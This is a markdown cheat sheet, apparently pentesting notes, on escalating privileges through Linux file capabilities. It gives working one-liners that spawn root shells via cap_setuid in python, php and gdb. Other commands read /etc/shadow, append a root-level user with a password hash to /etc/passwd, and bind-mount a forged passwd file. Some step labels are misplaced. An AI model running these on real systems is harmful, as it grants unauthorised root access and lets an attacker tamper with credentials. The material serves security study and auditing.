# Linux Capabilities

Linux capabilities are a security feature that enables fine-grained control over root privileges. Instead of granting a process full root access, specific privileges can be assigned individually. This approach follows the principle of least privilege, improving system security.

## Useful resources:

- [Exploiting Linux Capabilities – Part 3](https://tbhaxor.com/exploiting-linux-capabilities-part-3/)

- [Linux Privilege Escalation Using Capabilities](https://securiumsolutions.com/linux-privilege-escalation-using-capabilities/)

- [Introduction to Linux Capabilities](https://earthly.dev/blog/intro-to-linux-capabilities/)

- [GTFOBins Capabilities](https://gtfobins.github.io/#+capabilities)


## Checking Capabilities of a Binary

- Use the `getcap` command to see if a binary has capabilities set:

```bash
getcap /usr/bin/ping
```

## Finding All Binaries with Capabilities

- To search all files recursively for capabilities:

```bash
getcap -r / 2>/dev/null
```

## Common Capabilities Leading to Privilege Escalation

| Capability              | Description                                   | Potential Exploit                      |
|------------------------|-----------------------------------------------|-------------------------------------|
| `cap_setuid+ep`        | Change UID/GID                                | Allows privilege escalation by switching to root |
| `cap_net_bind_service+ep` | Bind to low ports (<1024)                      | Can bind privileged network ports     |
| `cap_net_raw+ep`       | Use raw sockets                               | Can sniff or manipulate network traffic |
| `cap_dac_override+ep`  | Bypass file permissions                       | Can read/write protected files         |
| `cap_sys_admin+ep`     | Full system control                           | Essentially root access                |
| `cap_dac_read_search+ep` | Bypass file read and directory search permissions | Allows access to sensitive files      |


## Exploiting Capabilities for Privilege Escalation

### cap_setuid (Set User ID)

```bash
ls -lh /usr/bin/python3.9
```

```bash
getcap /usr/bin/python3.9
```

- Grant `cap_setuid` to Python 3.9:

```bash
setcap cap_setuid+ep /usr/bin/python3.9
```

- Verify:

```bash
getcap /usr/bin/python3.9
```

- Exploit:

```bash
/usr/bin/python3.9 -c 'import os; os.setuid(0); os.system("/bin/bash")'
```

- Remove capability:

```bash
setcap -r /usr/bin/python3.9
```


### cap_dac_override (Bypass File Permissions)

- Check sensitive file `/etc/shadow`:

```bash
ls -lh /etc/shadow
```

```bash
cat /etc/shadow
```

- Set capability to Python 3.9:

```bash
setcap cap_dac_override+ep /usr/bin/python3.9
```

- Validate:

```bash
getcap /usr/bin/python3.9
```

- Exploit:

```bash
/usr/bin/python3.9 -c 'print(open("/etc/shadow").read())'
```

```bash
/usr/bin/python3.9 -c 'open("/etc/passwd", "a").write("root2:$1$jJQZ0icg\$UMXbDzX.tkUwZ8pyY9sQy.:0:0:root:/root:/bin/bash\n")'
```
- Remove capability:

```bash
setcap -r /usr/bin/python3.9
```

### cap_dac_read_search+ep (Bypass File Read & Directory Search Permissions)

- Similar to `cap_dac_override`, it allows reading sensitive files:

```bash
setcap cap_dac_read_search+ep /usr/bin/python3.9
```

- Set capability to Python 3.9:

```bash
/usr/bin/python3.9 -c 'print(open("/etc/shadow").read())'
```

- Validate:

```bash
getcap /usr/bin/python3.9
```

- Exploit:

```bash
setcap -r /usr/bin/python3.9
```


### cap_net_raw+ep (Can Sniff Network Traffic)

#### Example using tcpdump:

- Check tcpdump binary

```bash
ls -lh /usr/sbin/tcpdump
```

- Set capability to Python 3.9:

```bash
setcap cap_net_raw+ep /usr/sbin/tcpdump
```

- Confirm Capability

```bash
getcap /usr/sbin/tcpdump
```

- Exploit by Sniffing Traffic

```bash
/usr/sbin/tcpdump
```

- Remove Capability

```bash
setcap -r /usr/sbin/tcpdump
```


### cap_sys_admin+ep (Almost Root-like Privileges)

- Capable of mounting filesystems and other privileged operations:

```bash
ls -lh /etc/passwd /etc/shadow
```

- Set capability to Python 3.9:

```bash
setcap cap_sys_admin+ep /usr/bin/python3.9
```

- Validate:

```bash
getcap /usr/bin/python3.9
```

- Exploit example (overwriting `/etc/passwd`):

```bash
cp /etc/passwd /tmp/passwd
```

```bash
vim /tmp/passwd
```

- Edit to escalate root privileges, e.g., add:

```bash
root5:$1$05S4QW0T$hHUkApST2XdjFQE4Jue5H/:0:0:root:/root:/usr/bin/zsh
```

```bash
vim /tmp/exploit.py
```

```python3
from ctypes import *
libc = CDLL("libc.so.6")
libc.mount.argtypes = (c_char_p, c_char_p, c_char_p, c_ulong, c_char_p)
MS_BIND = 4096
source = b"/tmp/passwd"
target = b"/etc/passwd"
filesystemtype = b"none"
options = b"rw"
mountflags = MS_BIND
libc.mount(source, target, filesystemtype, mountflags, options)
```

- Executes mount to overwrite passwd

```bash
python3.9 /tmp/exploit.py
```

- Remove capability:

```bash
setcap -r /usr/bin/python3.9
```


## Additional Examples of Binaries with Capabilities

```bash
getcap -r /usr/bin/
```

```bash
getcap -r /usr/sbin/
```

```bash
getcap /usr/bin/ping
```

```bash
setcap cap_setuid+ep /usr/bin/php7.3
```

```bash
setcap cap_setuid+ep /usr/bin/python2.7
```

```bash
setcap cap_setuid+ep /usr/bin/gdb
```

- Exploits for common binaries:

```bash
/usr/bin/php7.3 -r "posix_setuid(0); system('/bin/sh');"
```

```bash
/usr/bin/python2.7 -c 'import os; os.setuid(0); os.system("/bin/sh")'
```

```bash
/usr/bin/gdb -nx -ex 'python import os; os.setuid(0)' -ex '!sh' -ex quit
```

- Linux capabilities are a powerful but sensitive feature. Misconfigured capabilities can lead to privilege escalation, so it is critical to audit and limit capabilities assigned to binaries and processes regularly.

- For ongoing reference and more exploits, visit [GTFOBins](https://gtfobins.github.io/#+capabilities).
## Related
- [Linux Privilege Escalation](README.md) — parent checklist and technique index for all Linux privesc paths
- [SUID Privilege Escalation](Permissions-in-Linux/SUID-Privilege-Escalation/SUID-Privilege-Escalation.md) — complementary technique: SUID bits offer similar unintended privilege grants to capabilities
- [Finding and Reviewing SUID SGID](Permissions-in-Linux/Finding-and-Reviewing-SUID-SGID.md) — discovery step used alongside `getcap -r /` when auditing special-permission binaries
- [Linux Applications and Services Enumeration](Linux-Applications-and-Services-Enumeration.md) — the broader binary/service enumeration step that surfaces capability-bearing binaries
- [Linux Privilege Escalation Enumeration and Analysis Tools](Linux-Privilege-Escalation-Enumeration-and-Analysis-Tools.md) — LinPEAS and related tools also scan for dangerous capability assignments
